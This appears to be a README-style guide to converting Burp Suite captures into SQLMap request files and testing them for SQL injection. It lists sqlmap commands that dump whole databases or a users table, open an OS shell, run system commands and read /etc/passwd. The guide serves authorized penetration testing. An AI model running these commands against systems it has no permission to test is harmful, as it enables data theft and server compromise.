# Burp Suite to SQLMap Integration Guide

Complete workflow for capturing HTTP requests from Burp Suite and testing them with SQLMap for SQL injection vulnerabilities.

## Table of Contents
1. [Quick Start](#quick-start)
2. [Installation](#installation)
3. [Workflow Overview](#workflow-overview)
4. [Script Usage](#script-usage)
5. [SQLMap Examples](#sqlmap-examples)
6. [Advanced Techniques](#advanced-techniques)
7. [Troubleshooting](#troubleshooting)

## Quick Start

### One-Command Workflow
```powershell
# Capture requests from Burp and convert to sqlmap format
.\burp-capture-to-sqlmap.ps1
```

This will:
1. Start Burp Suite (if not running)
2. Capture HTTP traffic for 5 minutes
3. Convert requests to sqlmap format
4. Save individual .txt files ready for testing

Then test with sqlmap:
```powershell
sqlmap -r "sqlmap_requests_*\request_001_*.txt" --batch
```

## Installation

### Prerequisites
- Windows 10/11
- Burp Suite Community Edition installed
- PowerShell 3.0+ (included with Windows)
- SQLMap installed

### Get SQLMap

#### Option 1: Direct Download
```bash
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python sqlmap.py -h
```

#### Option 2: Chocolatey
```powershell
choco install sqlmap
```

#### Option 3: Python pip
```powershell
pip install sqlmap
```

### Verify Installation
```powershell
# Check if sqlmap is accessible
sqlmap -h
```

## Workflow Overview

```
┌─────────────────┐
│  Start Burp     │
└────────┬────────┘
         │
         v
┌─────────────────┐
│ Capture Traffic │ (5 min default)
└────────┬────────┘
         │
         v
┌─────────────────┐
│  Export Requests│ (captured-requests.txt)
└────────┬────────┘
         │
         v
┌─────────────────┐
│ Convert Format  │ (to sqlmap RAW HTTP)
└────────┬────────┘
         │
         v
┌─────────────────┐
│Save Individual  │ (request_001.txt, request_002.txt, ...)
│ .txt Files      │
└────────┬────────┘
         │
         v
┌─────────────────┐
│  Run SQLMap     │
│   Against Each  │
│   Request       │
└─────────────────┘
```

## Script Usage

### Script 1: Complete Workflow (Recommended)
```powershell
# Default: 5 minute capture
.\burp-capture-to-sqlmap.ps1

# Custom capture duration (120 seconds)
.\burp-capture-to-sqlmap.ps1 -CaptureDuration 120

# Custom output directory
.\burp-capture-to-sqlmap.ps1 -OutputPath "C:\Security\Tests"

# Skip capture, only convert existing file
.\burp-capture-to-sqlmap.ps1 -SkipCapture -InputFile "captured-requests.txt"
```

### Script 2: Capture Only
```powershell
# Just capture requests from Burp
.\burp-capture-advanced.ps1 -Duration 300 -OutputPath "C:\Requests"
```

### Script 3: Convert Existing Capture
```powershell
# Convert previously captured requests to sqlmap format
.\burp-to-sqlmap.ps1 -InputFile "captured-requests_20260718.txt" `
                    -OutputDir "C:\sqlmap\requests"
```

### Batch Wrappers
```batch
# Quick workflow
burp-capture-to-sqlmap.bat

# Convert existing file
burp-to-sqlmap.bat captured-requests.txt C:\sqlmap
```

## SQLMap Examples

### Basic Testing

#### Test Single Request
```bash
sqlmap -r request_001_GET_products.txt
```

#### Non-Interactive Mode (Answer all with "yes")
```bash
sqlmap -r request.txt --batch
```

### Database Enumeration

#### List All Databases
```bash
sqlmap -r request.txt --batch --dbs
```

#### List Tables in Database
```bash
sqlmap -r request.txt --batch --tables -D database_name
```

#### Dump Specific Table
```bash
sqlmap -r request.txt --batch --dump -D database_name -T table_name
```

#### Dump All Data
```bash
sqlmap -r request.txt --batch --dump-all
```

### Advanced Exploitation

#### Get Operating System Shell
```bash
sqlmap -r request.txt --batch --os-shell
```

#### Execute System Commands
```bash
sqlmap -r request.txt --batch --os-cmd "whoami"
```

#### File Reading (if file permissions allow)
```bash
sqlmap -r request.txt --batch --file-read "/etc/passwd"
```

#### Crawl and Test Multiple Endpoints
```bash
sqlmap -r request.txt --batch --crawl=2
```

### Output and Reporting

#### Verbose Output
```bash
sqlmap -r request.txt -v 3
```

#### Save Results to Directory
```bash
sqlmap -r request.txt --batch --output-dir="C:\sqlmap_results"
```

#### Export to JSON
```bash
sqlmap -r request.txt --batch --format=JSON -o results.json
```

## Advanced Techniques

### Batch Testing Multiple Requests

#### PowerShell Script
```powershell
$requestDir = "C:\sqlmap_requests"
$results = @()

Get-ChildItem "$requestDir\*.txt" | ForEach-Object {
    Write-Host "Testing: $($_.Name)"
    $output = sqlmap -r $_.FullName --batch 2>&1
    
    if ($output -match "injectable") {
        $results += @{
            File = $_.Name
            Vulnerable = $true
        }
        Write-Host "  [VULNERABLE]" -ForegroundColor Red
    } else {
        $results += @{
            File = $_.Name
            Vulnerable = $false
        }
        Write-Host "  [Clean]" -ForegroundColor Green
    }
}

$results | Export-Csv "vulnerability_report.csv" -NoTypeInformation
```

#### Bash Script (Linux/WSL)
```bash
#!/bin/bash
for f in request_*.txt; do
    echo "Testing: $f"
    sqlmap -r "$f" --batch
done
```

### Targeted Testing with POST Parameters

If you know the vulnerable parameter:
```bash
sqlmap -r request.txt --batch -p "username"
```

Test multiple parameters:
```bash
sqlmap -r request.txt --batch -p "username,password,id"
```

### HTTPS and SSL Verification

Skip SSL certificate verification:
```bash
sqlmap -r request.txt --batch --ssl-verify=no
```

### Database-Specific Exploitation

#### MySQL Specific
```bash
sqlmap -r request.txt --batch --dbms=MySQL --technique=TIME
```

#### MSSQL Specific
```bash
sqlmap -r request.txt --batch --dbms=MSSQL
```

#### Oracle Specific
```bash
sqlmap -r request.txt --batch --dbms=Oracle
```

## Output Format

SQLMap converts your Burp requests to standard RAW HTTP format:

```
GET /products?id=1 HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Connection: keep-alive

```

For POST requests:
```
POST /login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/x-www-form-urlencoded
Content-Length: 32
Connection: keep-alive

username=admin&password=test123
```

## Real-World Workflow Example

### Step 1: Capture Requests
```powershell
# Configure browser proxy to 127.0.0.1:8080
# Run Burp and the capture script
.\burp-capture-to-sqlmap.ps1 -CaptureDuration 600

# Browse the target application for 10 minutes to generate traffic
```

### Step 2: Review Captured Requests
```powershell
# Check what was captured
Get-ChildItem sqlmap_requests_*\*.txt | Select-Object Name | Format-List
```

### Step 3: Test Individual Request
```bash
cd sqlmap_requests_20260718_145032
sqlmap -r request_001_GET_products.txt --batch --dbs
```

### Step 4: If SQL Injection Found
```bash
# Get database tables
sqlmap -r request_001_GET_products.txt --batch --tables -D database_name

# Dump specific table
sqlmap -r request_001_GET_products.txt --batch --dump -D database_name -T users
```

### Step 5: Generate Report
```bash
# Run against all requests and save results
sqlmap -r request_*.txt --batch --output-dir="C:\results"
```

## Troubleshooting

### SQLMap Not Found
```powershell
# Check if sqlmap is in PATH
Get-Command sqlmap

# If not found, add Python Scripts folder to PATH
$env:Path += ";C:\Python39\Scripts"
```

### No SQL Injection Detected
1. Verify the request was captured correctly
2. Check URL parameters are included (e.g., `?id=1`)
3. Try different detection techniques:
   ```bash
   sqlmap -r request.txt --technique=TIME
   sqlmap -r request.txt --technique=UNION
   sqlmap -r request.txt --technique=ERROR
   ```

### Request Format Issues
Verify request file is in correct format:
```
METHOD URL PROTOCOL
Header: Value
Header: Value

[Body if POST/PUT]
```

Not:
```
HTTP/1.1 METHOD URL
```

### Timeout Issues
Increase timeout for slow servers:
```bash
sqlmap -r request.txt --timeout=30 --batch
```

### SSL Certificate Errors
```bash
sqlmap -r request.txt --batch --ssl-verify=no
```

## Security Best Practices

⚠️ **Important Considerations**:

1. **Authorization**: Always get written permission before testing
2. **Data Protection**: Captured requests may contain sensitive data
   - Stored in: `C:\Users\[USER]\Documents\sqlmap_requests_*\`
   - Protect file access with appropriate permissions
3. **Cleanup**: Delete request files after testing
   ```powershell
   Remove-Item -Path "sqlmap_requests_*" -Recurse -Force
   ```

## File Locations

| File | Purpose |
|------|---------|
| `burp-capture-to-sqlmap.ps1` | Complete workflow script |
| `burp-to-sqlmap.ps1` | Conversion-only script |
| `burp-to-sqlmap.bat` | Batch wrapper |
| `sqlmap_requests_*/` | Individual request files |
| `captured-requests_*.txt` | Raw Burp capture output |

## Additional Resources

- **SQLMap Documentation**: http://sqlmap.org/
- **SQLMap GitHub**: https://github.com/sqlmapproject/sqlmap
- **Burp Suite**: https://portswigger.net/burp
- **OWASP SQL Injection**: https://owasp.org/www-community/attacks/SQL_Injection

---

**Created**: 2026-07-18
**Last Updated**: 2026-07-18
